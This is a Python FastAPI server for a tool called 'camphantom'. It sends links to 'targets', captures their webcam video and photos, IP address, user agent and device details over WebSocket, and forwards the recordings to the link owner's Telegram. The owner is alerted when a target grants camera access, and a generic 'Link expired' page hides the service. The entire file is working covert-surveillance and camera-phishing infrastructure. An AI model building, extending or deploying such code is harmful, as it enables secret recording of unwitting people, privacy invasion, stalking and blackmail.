"""FastAPI app: serves the capture page, receives camera streams over WebSocket,
and mounts the admin panel.

v3.0 capture pipeline:
  client --ws--> session (resumable by sid) --> .webm on disk --> ffmpeg (H.264 mp4)
         --> captures table --> delivery worker (with retries) --> owner's Telegram chat
"""
import asyncio
import base64
import json
import time
import urllib.request
from contextlib import asynccontextmanager
from datetime import datetime, timezone

from fastapi import FastAPI, WebSocket, WebSocketDisconnect
from fastapi.responses import HTMLResponse, JSONResponse, RedirectResponse

import config
import db
import delivery
import media
import runtime
from admin import router as admin_router

_STARTED_AT = time.time()

_LANDING = (config.WEB_DIR / "index.html").read_text(encoding="utf-8")

_PAGE_CSS = """<style>body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;
background:#0a0e16;color:#cbd5e1;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',sans-serif;
text-align:center;padding:20px}</style>"""

INVALID_PAGE = f"""<!doctype html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>Link expired</title>
{_PAGE_CSS}</head><body><div>
<h1 style="font-size:20px">This link is no longer active</h1>
<p style="color:#8b9bb4;font-size:14px">Please ask for a new link.</p></div></body></html>"""

BANNED_PAGE = INVALID_PAGE

# --- active capture sessions: key = "<code>:<sid>" ---
_SESSIONS: dict[str, dict] = {}
_DONE: set[str] = set()
_PENDING: dict[str, asyncio.Task] = {}
_LOCK = asyncio.Lock()
RESUME_GRACE_SECONDS = 12


def _now_str() -> str:
    return datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")


def _clean_sid(sid) -> str:
    out = "".join(ch for ch in str(sid or "") if ch.isalnum())[:14]
    return out or "s"


@asynccontextmanager
async def lifespan(app: FastAPI):
    tasks = [asyncio.create_task(delivery.delivery_worker())]
    if config.KEEPALIVE and config.PUBLIC_URL.startswith("http"):
        tasks.append(asyncio.create_task(_keepalive_loop()))
    try:
        yield
    finally:
        for t in tasks:
            t.cancel()


async def _keepalive_loop():
    """Render free web services sleep after ~15 min without traffic. Ping ourselves."""
    url = config.PUBLIC_URL.rstrip("/") + "/healthz"
    await asyncio.sleep(45)
    while True:
        try:
            await asyncio.to_thread(lambda: urllib.request.urlopen(url, timeout=20).read())
        except Exception:
            pass
        await asyncio.sleep(600)


app = FastAPI(docs_url=None, redoc_url=None, openapi_url=None, lifespan=lifespan)
app.include_router(admin_router)


@app.get("/healthz")
async def healthz():
    """Render health check + uptime pinger target."""
    return JSONResponse({
        "ok": True,
        "service": "camphantom",
        "version": config.VERSION,
        "uptime": int(time.time() - _STARTED_AT),
    })


@app.get("/")
async def root():
    return HTMLResponse(INVALID_PAGE, status_code=404)


@app.get("/admin")
async def admin_redirect():
    return RedirectResponse("/admin/", status_code=307)


def _link_usable(link) -> bool:
    if not link or not link.get("enabled"):
        return False
    try:
        mu = link.get("max_uses")
        if mu is not None and int(link.get("uses") or 0) >= int(mu):
            return False
    except (TypeError, ValueError):
        pass
    return True


@app.get("/c/{code}", response_class=HTMLResponse)
async def landing(code: str):
    link = db.get_link(code)
    if not _link_usable(link):
        return HTMLResponse(INVALID_PAGE, status_code=404)
    owner_user = db.get_user(link.get("owner_tg_id")) if link.get("owner_tg_id") else None
    if owner_user and owner_user.get("banned"):
        return HTMLResponse(BANNED_PAGE, status_code=404)

    delay = db.effective_delay(link, owner_user)
    max_seconds = link.get("seconds") or db.get_int_setting("default_seconds") or config.MAX_CAPTURE_SECONDS
    max_seconds = max(5, min(300, int(max_seconds)))
    mode = link.get("mode") or "full"
    camera = link.get("camera") or "user"
    burst = max(1, min(12, db.get_int_setting("burst_photos") or 5))

    html = (
        _LANDING.replace("__CAM_CODE_VALUE__", code)
        .replace("__MAX_MS_VALUE__", str(int(max_seconds * 1000)))
        .replace("__DELAY_MS_VALUE__", str(int(delay * 1000)))
        .replace("__MODE_VALUE__", mode)
        .replace("__CAMERA_VALUE__", camera)
        .replace("__BURST_VALUE__", str(burst))
    )
    return HTMLResponse(html, headers={"Cache-Control": "no-store"})


def _decode_b64_image(data_url: str) -> bytes | None:
    try:
        b64 = data_url
        if "," in b64:
            head, b64 = b64.split(",", 1)
            if "base64" not in head and not head.startswith("data:image"):
                b64 = data_url
        raw = base64.b64decode(b64, validate=False)
        if not raw or len(raw) > 12 * 1024 * 1024:
            return None
        return raw
    except Exception:
        return None


def _session_device_meta(sess: dict) -> dict:
    meta = dict(sess.get("device") or {})
    meta["ip"] = sess.get("ip") or ""
    meta["ua"] = sess.get("ua") or meta.get("ua") or ""
    meta["ts_human"] = _now_str()
    return meta


async def _notify_visit(sess: dict) -> None:
    """Tell the link owner that the target opened the link and allowed camera access."""
    try:
        if not db.get_int_setting("notify_visits"):
            return
    except Exception:
        return
    bot = runtime.bot
    link = db.get_link(sess["code"])
    owner = (link or {}).get("owner_tg_id")
    if bot is None or not owner:
        return
    try:
        meta = _session_device_meta(sess)
        lbl = (link or {}).get("label")
        head = f"👁 <b>Link opened — camera allowed</b>\n🔗 <code>{sess['code']}</code>"
        if lbl:
            head += f" — {_esc(str(lbl))}"
        text = head + "\n" + "\n".join(delivery.device_lines(meta))
        await bot.send_message(int(owner), text[:1024])
    except Exception as e:
        print(f"[capture] visit notify failed: {e}")


def _esc(s: str) -> str:
    import html as _html
    return _html.escape(str(s or ""))


async def _handle_photo(sess: dict, obj: dict) -> None:
    link = db.get_link(sess["code"])
    if not link:
        return
    raw = _decode_b64_image(obj.get("data", ""))
    if not raw:
        return
    idx = obj.get("index", 0)
    try:
        idx = int(idx)
    except (TypeError, ValueError):
        idx = 0
    path = config.MEDIA_DIR / f"{sess['code']}_{sess['ts']}_p{idx}.jpg"
    try:
        path.write_bytes(raw)
    except Exception as e:
        print(f"[capture] photo write failed: {e}")
        return
    meta = _session_device_meta(sess)
    meta["quality"] = obj.get("quality")
    cid = db.add_capture(sess["code"], link.get("owner_tg_id"), "photo", path, len(raw), meta)
    asyncio.create_task(delivery.deliver_capture(cid))


async def _finalize_session(key: str) -> None:
    async with _LOCK:
        sess = _SESSIONS.pop(key, None)
        _DONE.add(key)
        if len(_DONE) > 400:
            for k in list(_DONE)[:200]:
                _DONE.discard(k)
    if not sess or sess.get("finalized"):
        return
    sess["finalized"] = True
    try:
        sess["f"].close()
    except Exception:
        pass

    path = sess["path"]
    vbytes = int(sess.get("bytes") or 0)
    if vbytes <= 0:
        try:
            path.unlink(missing_ok=True)
        except Exception:
            pass
        return

    mp4 = None
    try:
        mp4 = await media.to_mp4(path)
    except Exception as e:
        print(f"[capture] transcode error: {e}")

    final = mp4 if mp4 else path
    if mp4:
        try:
            path.unlink(missing_ok=True)
        except Exception:
            pass

    try:
        size = final.stat().st_size
    except OSError:
        return
    if size <= 0:
        return

    link = db.get_link(sess["code"]) or {}
    meta = _session_device_meta(sess)
    if sess.get("started"):
        meta["duration_sec"] = round(time.time() - sess["started"], 1)
    meta["webm_bytes"] = vbytes
    meta["converted"] = bool(mp4)
    try:
        cid = db.add_capture(sess["code"], link.get("owner_tg_id"), "video", final, size, meta)
    except Exception as e:
        print(f"[capture] db error: {e}")
        return
    asyncio.create_task(delivery.deliver_capture(cid))


async def _finalize_later(key: str) -> None:
    """Wait a bit for the client to reconnect before closing the session."""
    try:
        await asyncio.sleep(RESUME_GRACE_SECONDS)
    except asyncio.CancelledError:
        return
    _PENDING.pop(key, None)
    await _finalize_session(key)


@app.websocket("/ws/{code}")
async def ws_capture(ws: WebSocket, code: str):
    link = db.get_link(code)
    owner_user = db.get_user(link.get("owner_tg_id")) if link and link.get("owner_tg_id") else None

    # Accept reconnects for an in-flight session even if the link just got used up.
    has_active = any(k.startswith(code + ":") for k in _SESSIONS)
    if not link or (owner_user and owner_user.get("banned")) or (not _link_usable(link) and not has_active):
        await ws.accept()
        await ws.close(code=4404)
        return

    await ws.accept()
    ua = ws.headers.get("user-agent", "")
    ip = (ws.headers.get("x-forwarded-for", "").split(",")[0].strip()
          or (ws.client.host if ws.client else ""))

    key = None
    try:
        while True:
            msg = await ws.receive()
            if msg["type"] == "websocket.disconnect":
                break

            data = msg.get("bytes")
            if data is not None and data:
                sess = _SESSIONS.get(key) if key else None
                if not sess:
                    continue
                try:
                    sess["f"].write(data)
                    sess["bytes"] += len(data)
                except Exception:
                    break
                if sess["bytes"] > config.MAX_CAPTURE_BYTES:
                    await ws.send_text(json.dumps({"type": "limit"}))
                    break
                continue

            text = msg.get("text")
            if not text:
                continue
            try:
                obj = json.loads(text)
            except Exception:
                continue
            t = obj.get("type")

            if t == "hello":
                sid = _clean_sid(obj.get("sid"))
                key = f"{code}:{sid}"
                # resumed connection within the grace window? cancel the pending finalize
                for k in list(_PENDING.keys()):
                    if k == key:
                        t = _PENDING.pop(k)
                        t.cancel()
                if key in _DONE:
                    sid = _clean_sid(sid + "x" + str(int(time.time()) % 1000))
                    key = f"{code}:{sid}"
                device = obj.get("device") or {}
                if isinstance(device, dict):
                    device["ua"] = ua
                sess = _SESSIONS.get(key)
                if sess is None:
                    fresh = db.get_link(code)
                    if not fresh:
                        await ws.close(code=4404)
                        return
                    try:
                        mu = fresh.get("max_uses")
                        if mu is not None and int(fresh.get("uses") or 0) >= int(mu) and not has_active:
                            await ws.close(code=4404)
                            return
                    except (TypeError, ValueError):
                        pass
                    uses, max_uses, disabled = db.bump_link_use(code)
                    ts = int(time.time())
                    path = config.MEDIA_DIR / f"{code}_{ts}_{sid}.webm"
                    f = open(path, "ab" if path.exists() else "wb")
                    visit_id = db.add_visit(code, ip, ua, device if isinstance(device, dict) else {})
                    sess = {
                        "code": code, "sid": sid, "path": path, "f": f, "bytes": 0,
                        "ts": ts, "visit_id": visit_id, "ip": ip, "ua": ua,
                        "device": device if isinstance(device, dict) else {},
                        "started": None, "finalized": False,
                    }
                    _SESSIONS[key] = sess
                    if disabled:
                        print(f"[capture] link {code} reached max uses ({uses}/{max_uses})")
                else:
                    # resumed connection: refresh device info
                    if isinstance(device, dict) and device:
                        sess["device"] = device
                        db.set_visit_device(sess["visit_id"], device)
                await ws.send_text(json.dumps({"type": "ready", "sid": sid}))
                continue

            if not key:
                continue
            sess = _SESSIONS.get(key)
            if not sess:
                continue

            if t == "device" and isinstance(obj.get("device"), dict):
                sess["device"].update(obj["device"])
                db.set_visit_device(sess["visit_id"], sess["device"])
            elif t == "granted":
                db.mark_visit_granted(sess["visit_id"])
                if not sess.get("visit_notified"):
                    sess["visit_notified"] = True
                    asyncio.create_task(_notify_visit(sess))
            elif t == "started":
                sess["started"] = time.time()
            elif t == "photo":
                asyncio.create_task(_handle_photo(sess, obj))
            elif t == "ping":
                try:
                    await ws.send_text(json.dumps({"type": "pong"}))
                except Exception:
                    pass
            elif t == "finish":
                try:
                    await ws.send_text(json.dumps({"type": "ack"}))
                except Exception:
                    pass
                await _finalize_session(key)
                key = None
    except WebSocketDisconnect:
        pass
    except Exception as e:
        print(f"[capture] ws error: {e}")
    finally:
        if key and key in _SESSIONS:
            if key not in _PENDING:
                _PENDING[key] = asyncio.create_task(_finalize_later(key))
        try:
            await ws.close()
        except Exception:
            pass
